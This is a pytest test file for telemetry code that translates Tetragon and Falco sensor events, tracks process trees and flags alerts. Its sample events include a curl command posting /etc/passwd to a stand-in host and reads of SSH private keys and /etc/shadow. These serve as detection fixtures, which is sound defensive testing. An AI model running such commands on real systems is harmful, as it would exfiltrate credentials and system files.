import json
import sys
import time

import pytest

from telemetry.ebpf import EbpfError
from telemetry.sources import ExternalCollector, TreeTracker, translate_falco, translate_tetragon

TETRAGON_EXEC = {
    "process_exec": {
        "process": {"pid": 200, "uid": 1000, "binary": "/usr/bin/curl", "arguments": "-s -X POST https://x.test -d @/etc/passwd"},
        "parent": {"pid": 100, "binary": "/usr/bin/python3"},
    },
    "node_name": "n1",
}


def test_tetragon_exec():
    ev = translate_tetragon(TETRAGON_EXEC)
    assert ev["ev"] == "exec" and ev["pid"] == 200 and ev["ppid"] == 100
    assert ev["file"] == "/usr/bin/curl"
    assert ev["argv"][:3] == ["/usr/bin/curl", "-s", "-X"]


def test_tetragon_connect_and_file_and_exit():
    connect = translate_tetragon({"process_kprobe": {
        "process": {"pid": 5, "binary": "/usr/bin/python3"}, "parent": {"pid": 1},
        "function_name": "tcp_connect",
        "args": [{"sock_arg": {"family": "AF_INET", "daddr": "203.0.113.9", "dport": 443}}],
    }})
    assert (connect["ev"], connect["addr"], connect["port"]) == ("connect", "203.0.113.9", 443)

    opened = translate_tetragon({"process_kprobe": {
        "process": {"pid": 5}, "parent": {"pid": 1}, "function_name": "security_file_permission",
        "args": [{"file_arg": {"path": "/home/u/.ssh/id_rsa"}}, {"int_arg": 4}],
    }})
    assert opened["ev"] == "open" and opened["path"] == "/home/u/.ssh/id_rsa" and opened["flags"] == 0

    written = translate_tetragon({"process_kprobe": {
        "process": {"pid": 5}, "function_name": "security_file_permission",
        "args": [{"file_arg": {"path": "/tmp/x"}}, {"int_arg": 2}],
    }})
    assert written["flags"] == 0o1

    assert translate_tetragon({"process_exit": {"process": {"pid": 5}, "parent": {"pid": 1}}})["ev"] == "exit"
    assert translate_tetragon({"something_else": {}}) is None


def test_tetragon_unmapped_probe_becomes_an_alert():
    ev = translate_tetragon({"process_kprobe": {
        "process": {"pid": 5}, "function_name": "security_bprm_check", "policy_name": "lockdown",
        "action": "KPROBE_ACTION_SIGKILL",
    }})
    assert ev["ev"] == "alert" and ev["rule"] == "lockdown" and ev["priority"] == "sigkill"


def test_falco_alerts():
    exec_ev = translate_falco({"rule": "R", "priority": "Warning", "output": "x", "output_fields": {
        "proc.pid": 7, "proc.ppid": 3, "proc.name": "sh", "proc.cmdline": "sh -c 'curl http://x'", "evt.type": "execve",
    }})
    assert exec_ev["ev"] == "exec" and exec_ev["argv"] == ["sh", "-c", "curl http://x"]

    opened = translate_falco({"output_fields": {"proc.pid": 7, "evt.type": "openat", "fd.name": "/etc/shadow",
                                                "evt.arg.flags": "O_RDONLY"}})
    assert opened["ev"] == "open" and opened["flags"] == 0
    writing = translate_falco({"output_fields": {"proc.pid": 7, "evt.type": "openat", "fd.name": "/tmp/a",
                                                 "evt.arg.flags": "O_WRONLY|O_CREAT"}})
    assert writing["flags"] == 0o1

    conn = translate_falco({"output_fields": {"proc.pid": 7, "evt.type": "connect",
                                              "fd.name": "10.0.0.2:51234->203.0.113.9:443"}})
    assert (conn["addr"], conn["port"]) == ("203.0.113.9", 443)

    generic = translate_falco({"rule": "Terminal shell in container", "priority": "Notice", "output": "a shell",
                               "output_fields": {"proc.pid": 7}})
    assert generic["ev"] == "alert" and generic["rule"] == "Terminal shell in container"

    assert translate_falco({"rule": "no pid", "output_fields": {}}) is None


def test_tree_tracker_follows_parents():
    t = TreeTracker()
    t.add_root(100)
    assert t.attribute(100) == 100
    assert t.attribute(200, ppid=100) == 100
    assert t.attribute(300, ppid=200) == 100  # grandchild
    assert t.attribute(999_999, ppid=5) is None
    t.forget(300)
    t.remove_root(100)
    assert t.attribute(200) is None


def feed_collector(lines):
    """A collector whose 'sensor' prints the given JSON lines then waits."""
    script = "import sys,time\nfor l in sys.stdin.read().splitlines(): print(l, flush=True)\ntime.sleep(30)\n"
    import subprocess

    def popen(cmd, **kw):
        kw["stdin"] = subprocess.PIPE
        proc = subprocess.Popen([sys.executable, "-c", script], **kw)
        proc.stdin.write("\n".join(json.dumps(x) for x in lines) + "\n")
        proc.stdin.close()
        return proc

    return ExternalCollector("tetragon", ["sensor"], popen=popen)


def test_collector_attributes_children_and_renders_like_ebpf():
    lines = [
        TETRAGON_EXEC,
        {"process_kprobe": {"process": {"pid": 200, "binary": "/usr/bin/curl"}, "parent": {"pid": 100},
                            "function_name": "tcp_connect",
                            "args": [{"sock_arg": {"family": "AF_INET", "daddr": "203.0.113.9", "dport": 443}}]}},
        {"process_exec": {"process": {"pid": 555, "binary": "/bin/ls"}, "parent": {"pid": 1}}},  # not ours
    ]
    c = feed_collector(lines)
    seen = []
    c.listeners.append(lambda root, ev: seen.append((root, ev["ev"])))
    c.track(100)
    c.start()
    try:
        deadline = time.time() + 5
        while (len(seen) < 2 or c.stats().get('filtered') != 1) and time.time() < deadline:
            time.sleep(0.05)
        batch = c.drain(100)
    finally:
        c.stop()
    assert seen == [(100, "exec"), (100, "connect")]
    assert "executed: /usr/bin/curl -s -X POST" in batch.text
    assert "connected to 203.0.113.9:443" in batch.text and "[EXTERNAL HOST]" in batch.text
    assert c.stats()["filtered"] == 1  # the unrelated process


def test_collector_needs_a_command_or_file_for_falco():
    with pytest.raises(EbpfError):
        ExternalCollector("falco")
    assert ExternalCollector("falco", path="/var/log/falco.json").command[-1] == "/var/log/falco.json"
    assert ExternalCollector("tetragon").command[:2] == ["tetra", "getevents"]


def test_collector_reports_a_sensor_that_cannot_start():
    c = ExternalCollector("tetragon", ["/nonexistent/tetra"])
    with pytest.raises(EbpfError):
        c.start()
    dead = ExternalCollector("tetragon", [sys.executable, "-c", "import sys; sys.stderr.write('no socket\\n'); sys.exit(3)"])
    with pytest.raises(EbpfError, match="no socket|exited"):
        dead.start()


def test_alert_lines_are_flagged():
    from telemetry.ebpf import render

    r = render({"ev": "alert", "pid": 7, "comm": "sh", "source": "falco", "rule": "Terminal shell",
                "priority": "warning", "output": "a shell was spawned"})
    assert r.flagged and "[FALCO ALERT, WARNING]" in r.text
